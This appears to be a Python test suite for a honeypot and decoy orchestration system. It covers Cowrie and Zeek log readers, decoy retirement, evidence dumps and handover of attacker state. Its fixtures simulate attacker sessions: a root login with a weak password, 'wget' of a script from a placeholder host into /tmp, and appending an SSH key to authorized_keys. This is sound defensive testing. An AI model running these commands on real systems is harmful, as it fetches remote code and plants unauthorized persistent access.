#!/usr/bin/env python3
import json
import os
import queue
import sys
import tempfile
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import handover as H
from decoy_manager import DecoyManager
from ingest_cowrie import CowrieReader
from ingest_zeek import ZeekConnReader
from orchestrator import NoExecutor
from peer_guard import PeerGuard
from probe_watcher import ProbeWatcher
from state_db import StateDB
from tail import Tail
import test_actions as TA
import test_orchestrator as TO

KEY = "ssh-ed25519 " + "C" * 68 + " op@kali"


def cowrie_tree():
    home = tempfile.mkdtemp(prefix="acdf_cowrie_")
    os.makedirs(os.path.join(home, "var", "log", "cowrie"))
    os.makedirs(os.path.join(home, "var", "lib", "cowrie", "downloads"))
    return home, os.path.join(home, "var", "log", "cowrie", "cowrie.json")


def line(eid, t, sid="s1", **kw):
    return json.dumps({"eventid": eid, "session": sid, "src_ip": TO.KALI, "timestamp": t, **kw})


def test_reader_keeps_file_events_and_resolves_outfile():
    home, path = cowrie_tree()
    r = CowrieReader(queue.Queue(), path)
    _, _, ev = r.parse(line("cowrie.session.file_download", 5.0, url="http://h/x.sh",
                            outfile="var/lib/cowrie/downloads/abc"))
    assert ev["outfile"] == os.path.join(home, "var/lib/cowrie/downloads/abc")
    _, _, ev = r.parse(line("cowrie.session.file_upload", 6.0, filename="y", outfile="/abs/y"))
    assert ev["outfile"] == "/abs/y" and r.n_skipped == 0


def test_downloaded_file_reaches_the_decoy_through_the_reader():
    home, path = cowrie_tree()
    blob = os.path.join(home, "var/lib/cowrie/downloads/sha1")
    with open(blob, "w") as f:
        f.write("echo hi\n")
    r = CowrieReader(queue.Queue(), path)
    o, clf, db, ex = TO.setup("Human")
    raw = [line("cowrie.session.connect", 100.0),
           line("cowrie.login.success", 101.0, username="root", password="123456"),
           line("cowrie.command.input", 102.0, input="cd /tmp"),
           line("cowrie.command.input", 103.0, input="wget http://h/x.sh"),
           line("cowrie.session.file_download", 103.5, url="http://h/x.sh",
                outfile="var/lib/cowrie/downloads/sha1"),
           line("cowrie.command.input", 104.0, input="ls"),
           line("cowrie.session.closed", 110.0)]
    for x in raw:
        o.handle(r.parse(x))
    (did, synced), = ex.login_jobs
    assert synced[0]["files"] == [{"path": "/tmp/x.sh", "src": blob}], synced[0]["files"]


def test_features_are_saved_with_the_session():
    o, clf, db, ex = TO.setup("Human")
    real = clf.classify

    def classify(cmds, login_ts=None, tty_records=None):
        r = real(cmds, login_ts, tty_records)
        if r["verdict"] != "Uncertain":
            r["features"] = {"icd_mean": 1.5, "n_lines": 3.0}
        return r
    clf.classify = classify
    TO.feed(o, TO.session())
    got = db.db.execute("SELECT features_json FROM sessions WHERE session_id = 's1'").fetchone()[0]
    assert json.loads(got) == {"icd_mean": 1.5, "n_lines": 3.0}


def test_noexecutor_has_every_method_the_orchestrator_calls():
    n = NoExecutor()
    assert n.request_deploy("1.2.3.4", "ssh", "rich") is None and n.add_logins("x", []) is None


def test_zeek_lines_before_the_header_are_counted():
    p = os.path.join(tempfile.mkdtemp(prefix="acdf_zeek_"), "conn.log")
    with open(p, "w") as f:
        f.write("1\tC1\t1.2.3.4\n")
    r = ZeekConnReader(queue.Queue(), p, from_start=True)
    assert r.parse("1\tC1\t1.2.3.4") is None and r.n_early == 1 and r.n_bad == 0


def test_tail_follows_a_truncated_file():
    p = os.path.join(tempfile.mkdtemp(prefix="acdf_tail_"), "log")
    with open(p, "w") as f:
        f.write("aaaa\nbbbb\n")
    t, stop, got = Tail(p, from_start=True, poll=0.05), threading.Event(), []

    def run():
        for x in t.lines(stop):
            got.append(x)
    threading.Thread(target=run, daemon=True).start()
    end = time.time() + 3
    while len(got) < 2 and time.time() < end:
        time.sleep(0.02)
    with open(p, "w") as f:
        f.write("c\n")
    while len(got) < 3 and time.time() < end:
        time.sleep(0.02)
    stop.set()
    assert got == ["aaaa", "bbbb", "c"], got


def rec(src, port=3306, ts=0.0, state="REJ"):
    return {"proto": "tcp", "id.resp_h": TO.HOST, "id.resp_p": port, "id.orig_h": src, "ts": ts,
            "conn_state": state, "uid": "C"}


def test_probe_watcher_forgets_old_addresses_and_keeps_its_filters():
    w = ProbeWatcher(TO.HOST, [3306], window_s=60, max_keys=3)
    for i in range(6):
        assert w.check(rec(f"10.0.0.{i}", ts=100.0 * i)) is not None
    assert len(w.last) <= 3
    assert w.check(rec("10.0.0.5", ts=520.0)) is None and w.n_dup == 1
    assert w.check(rec("172.30.0.9", ts=600.0)) is None
    assert w.check(rec(TO.HOST, ts=600.0)) is None
    assert w.check(rec("10.0.0.7", ts=600.0, state="SF")) is None


def test_standby_failure_is_retried():
    ex, dm, db = TA.setup(standby=("sql",), fail=True, monitor_s=0.2)
    time.sleep(0.8)
    ex.stop(retire=True)
    assert len(TA.rows(db, "STANDBY_FAILED")) >= 2


class BrokenRedirector(TA.FakeRedirector):
    def add(self, *a):
        raise RuntimeError("iptables busy")


def test_failed_redirect_retires_the_decoy():
    rd = BrokenRedirector()
    ex, dm, db = TA.setup(redirector=rd)
    ex.request_deploy(TA.KALI, "sql", "default", trigger={"id": 1, "ts": time.time()})
    TA.drain(ex)
    did = dm.deployed[0][0]
    assert TA.rows(db, "REDIRECT_FAILED")[0]["decoy_id"] == did
    assert (did, "retired") in dm.retired and ex.counts(TA.KALI, "sql") == (0, False, 0)
    ex.stop(retire=True)


class GuardedRedirector(TA.FakeRedirector):
    def protected(self, ip):
        return "allow-listed (192.168.71.1/32)" if ip == "192.168.71.1" else None


def test_protected_address_gets_no_decoy():
    ex, dm, db = TA.setup(redirector=GuardedRedirector())
    ex.request_deploy("192.168.71.1", "ssh", "rich", trigger={"id": 9})
    TA.drain(ex)
    assert dm.deployed == [] and TA.rows(db, "DEPLOY_SKIPPED")[0]["trigger_id"] == 9
    assert ex.counts("192.168.71.1", "ssh") == (0, False, 0)
    ex.stop(retire=True)


def test_shared_sql_is_saved_before_the_epoch_changes():
    ex, dm, db, rd, m, clk = TA.mtd_setup()
    snaps = []
    dm.snapshot_sql = lambda did, tag: snaps.append((did, tag)) or f"evidence/{did}/{tag}.sql"
    old = dict(m.epoch)
    clk[0] = old["rotate_at"] + 1
    ex.q.put(("MTD_ROTATE", False))
    TA.drain(ex)
    assert snaps == [("sql-shared-aa", f"epoch{old['id']}-{old['persona']}")], snaps
    assert TA.rows(db, "MTD_SNAPSHOT")[0]["epoch"] == old["id"] and m.epoch["id"] == old["id"] + 1
    ex.stop(retire=True)


class FakeCont:
    def __init__(self, svc="ssh", status="running", logs_fail=False, dump=(0, b"-- dump\n")):
        self.id, self.attrs, self.status = "c1", {"Config": {}}, status
        self.labels = {"acdf.svc": svc, "acdf.decoy_id": f"{svc}-1"}
        self.logs_fail, self.dump, self.calls = logs_fail, dump, []

    def reload(self):
        pass

    def logs(self, **kw):
        if self.logs_fail:
            raise OSError(28, "No space left on device")
        return b"log\n"

    def exec_run(self, cmd, user=None, **kw):
        if cmd[0] == "mariadb-dump":
            return self.dump
        if cmd[0] == "tar":
            return 0, b"tgz"
        return 0, b""

    def pause(self):
        self.calls.append("pause")
        self.status = "paused"

    def unpause(self):
        self.calls.append("unpause")
        self.status = "running"

    def stop(self, timeout=None):
        self.calls.append("stop")

    def remove(self, force=False):
        self.calls.append("remove")


class FakeClient:
    def __init__(self, cont):
        self.containers = self
        self.cont = cont

    def list(self, all=False, filters=None):
        return [self.cont]


def dm_with(cont):
    return DecoyManager(client=FakeClient(cont), evidence_dir=tempfile.mkdtemp(prefix="acdf_ev_"),
                        out=lambda *_: None)


def test_failed_evidence_pauses_instead_of_removing():
    c = FakeCont(logs_fail=True)
    dm = dm_with(c)
    assert dm.retire("ssh-1") is None
    assert c.calls == ["pause"], c.calls


def test_paused_decoy_is_resumed_then_collected_and_removed():
    c = FakeCont(status="paused")
    dm = dm_with(c)
    ev = dm.retire("ssh-1")
    assert c.calls == ["unpause", "stop", "remove"], c.calls
    files = set(os.listdir(ev))
    assert {"docker.log", "inspect.json", "SHA256SUMS"} <= files


def test_sql_evidence_holds_a_database_dump():
    c = FakeCont(svc="sql")
    ev = dm_with(c).retire("sql-1")
    with open(os.path.join(ev, "mysql_dump.sql"), "rb") as f:
        assert f.read() == b"-- dump\n"
    with open(os.path.join(ev, "SHA256SUMS")) as f:
        assert "mysql_dump.sql" in f.read()


def test_failed_dump_is_noted_not_fatal():
    c = FakeCont(svc="sql", dump=(1, b"access denied"))
    ev = dm_with(c).retire("sql-1")
    assert "remove" in c.calls
    with open(os.path.join(ev, "notes.txt")) as f:
        assert "mysql dump" in f.read()


def test_snapshot_sql_writes_a_hashed_file():
    c = FakeCont(svc="sql")
    dm = dm_with(c)
    p = dm.snapshot_sql("sql-shared-aa", "epoch3-crm")
    assert p.endswith("epoch3-crm.sql") and os.path.exists(p)
    with open(os.path.join(os.path.dirname(p), "SHA256SUMS")) as f:
        assert "epoch3-crm.sql" in f.read()


class Res:
    def __init__(self, rc):
        self.returncode, self.stdout, self.stderr = rc, "", "nft: busy" if rc else ""


def test_peer_link_takes_back_half_made_rules():
    calls = []

    def run(args):
        calls.append(args)
        return Res(1 if len([c for c in calls if c[0] == "allow"]) == 3 else 0)
    p = PeerGuard(run=run)
    try:
        p.link("sql-bbbb", "172.30.0.6", [("ssh-aaaa", "172.30.0.5")], ["172.30.0.250"])
        raise AssertionError("no error")
    except RuntimeError:
        pass
    assert calls[-1] == ["remove", "sql-bbbb"], calls


def test_handover_reads_tee_and_home_variables():
    hs = H.HandoverState()
    hs.on_login("s", "1.2.3.4", "test")
    hs.on_command("s", "mkdir -p $HOME/.ssh")
    hs.on_command("s", f'echo "{KEY}" | tee -a ~/.ssh/authorized_keys > /dev/null')
    assert hs.export("1.2.3.4", "test")["keys"] == [KEY]
    hs2 = H.HandoverState()
    hs2.on_login("s", "1.2.3.4", "root")
    hs2.on_command("s", f'echo "{KEY}" >> ${{HOME}}/.ssh/authorized_keys')
    assert hs2.export("1.2.3.4", "root")["keys"] == [KEY]
    hs3 = H.HandoverState()
    hs3.on_login("s", "1.2.3.4", "test")
    hs3.on_command("s", f'echo "{KEY}" | tee ~/.ssh/authorized_keys')
    assert hs3.export("1.2.3.4", "test")["keys"] == []


def test_handover_memory_is_bounded():
    hs = H.HandoverState()
    hs.on_login("s", "1.2.3.4", "root")
    for i in range(H.MAX_PENDING + 20):
        hs.on_command("s", f"wget http://h/f{i}")
    assert len(hs.sessions["s"].pending) == H.MAX_PENDING
    old, H.MAX_ACCOUNTS = H.MAX_ACCOUNTS, 3
    try:
        for i in range(5):
            hs._acc(f"10.0.0.{i}", "root")
        assert len(hs.acc) == 3 and ("10.0.0.4", "root") in hs.acc
    finally:
        H.MAX_ACCOUNTS = old


def test_state_db_sets_the_profile():
    db = StateDB(os.path.join(tempfile.mkdtemp(prefix="acdf_db_"), "t.db"))
    db.add_decoy("ssh-1", "ssh", profile={"a": 1})
    db.set_decoy_profile("ssh-1", {"logins": ["root"]})
    got = db.db.execute("SELECT profile_json FROM decoys").fetchone()[0]
    assert json.loads(got) == {"logins": ["root"]}


if __name__ == "__main__":
    tests = [v for k, v in sorted(globals().items()) if k.startswith("test_")]
    for t in tests:
        t()
        print(f"  PASS {t.__name__}")
    print(f"[+] {len(tests)} tests passed")
